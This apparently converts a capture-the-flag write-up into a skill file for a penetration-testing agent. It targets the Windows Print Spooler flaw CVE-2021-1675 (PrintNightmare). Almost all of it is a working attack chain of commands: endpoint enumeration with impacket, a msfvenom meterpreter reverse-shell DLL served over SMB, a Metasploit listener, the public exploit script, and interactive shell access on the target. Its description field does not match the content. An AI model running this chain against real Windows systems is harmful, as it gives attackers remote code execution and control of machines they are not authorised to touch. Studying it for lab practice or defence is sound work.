---
id: challenge-windows-print-spooler-service-795b20
name: windows print spooler service
description: 1. Open Services. 2. We can find the Print Spooler on the Right Pane. 3. Double-click on it and see the details.
category: pwn
triggers: [windows print spooler service, general, unknown, windows, print, spooler, service]
tools: [python, file, wireshark, git, smbclient]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-cd76d0b15214
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# windows print spooler service

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-cd76d0b15214.json` (`TECH-3032EFA730B1A806`)
**Source validation:** `imported`

## When to use

- windows print spooler service
- general
- Unknown

## Steps

### 1. 1. Check If RPC Endpoints Exist

If MS-RPRN and MS-PAR endpoints are found, try the following steps.

```bash
impacket-rpcdump @ | egrep 'MS-RPRN|MS-PAR'
# Protocol: [MS-RPRN]: Print System Remote Protocol
# Protocol: [MS-PAR]: Print System Asynchronous Remote Protocol
```

### 2. 2. Create & Host Malicious DLL

We create a malicious DLL for reverse shell. Then host it with SMB server in local machine.

```bash
mkdir share
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST= LPORT= -f dll -o ./share/malicious.dll
```

### 3. 2. Create & Host Malicious DLL (command 2)

We create a malicious DLL for reverse shell. Then host it with SMB server in local machine.

```bash
impacket-smbserver share ./share/  -smb2support
```

### 4. 3. Start Local Listener

For receiving incoming connection, we need to prepare a listener.

```bash
msfconsole

msf > use exploit/multi/handler
msf > set payload windows/x64/meterpreter/reverse_tcp
msf > set lhost 
msf > set lport 

msf > run -j

# Started reverse tcp

msf > jobs
```

### 5. 4. Run Exploit

Now we should get a target shell in msfconsole.

```bash
git clone https://github.com/cube0x0/CVE-2021-1675
cd CVE-2021-1675
python3 CVE-2021-1675.py example.local/:@ '\\\share\malicious.dll'
```

### 6. 5. Interact with Target System

Enter the target system via msfconsole.

```bash
msf> sessions
msf> sessions -i 
meterpreter> shell

C:\Windows\system32> whoami
```

## Placeholders to review

`RPRN`, `PAR`, `LHOST`, `LPORT`, `CVE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
